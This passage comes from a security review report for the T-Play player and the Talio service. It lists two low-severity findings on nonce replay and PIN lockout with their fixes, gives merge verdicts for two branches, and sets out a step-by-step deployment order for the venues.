| R5-4 | Low | T-Play | Nonces are kept in memory only. A captured command was accepted again after the zone restarted, within the 300 s window. CONFIRMED. | Refuse a timestamp older than the server's start time, or store recent nonces on disk. |
| R5-5 | Low | T-Play | The PIN lock is per address. Where guest and staff phones reach the PC through one NAT address, 5 wrong tries locked out the staff's right PIN from that address (up to 10 min, repeatable). Other addresses and existing sessions are unaffected. CONFIRMED. | Accept this, or let a phone that held a session in the last 12 h get past the address lock. Document "no NAT between phones and the player". |

## Verdicts

- **T-Play (`claude/security-fixes`): ready to merge.** No finding above Low is left. R5-3, R5-4 and R5-5 can follow in a
  later release.
- **Talio (`claude/tplay-security`): ready to merge.** Deploying the function is still gated on R5-1, the staging check of
  the address header. R5-2 can follow.

## Final owner order

1. Run the read-only query at the top of `2026-12-13_tplay_security.sql` and fix the staff logins it lists.
2. On a staging project, deploy the new `talio-tplay` and send one request with forged `cf-connecting-ip` and
   `x-forwarded-for`. Deploy to production only if `first_ip` shows the real address. Set `TPLAY_TRUST_XFF` only if the last
   `x-forwarded-for` hop is the gateway; otherwise fix R5-1 first.
3. Merge Talio, apply the SQL file in production, deploy the function (JWT verification off), then deploy the web app.
4. Merge T-Play and release 0.5.5 on GitHub (assets carry their digest; keep signing consistent). 0.5.4 copies update with
   their old updater.
5. At each venue, on the same day:
   - Update every computer.
   - Phones sign in again, and PINs become 6 digits.
   - Allow private streams or music folders where Talio sends them.
   - Set clocks to automatic time.
   - Set "Listen only on this address" where guests share the network.
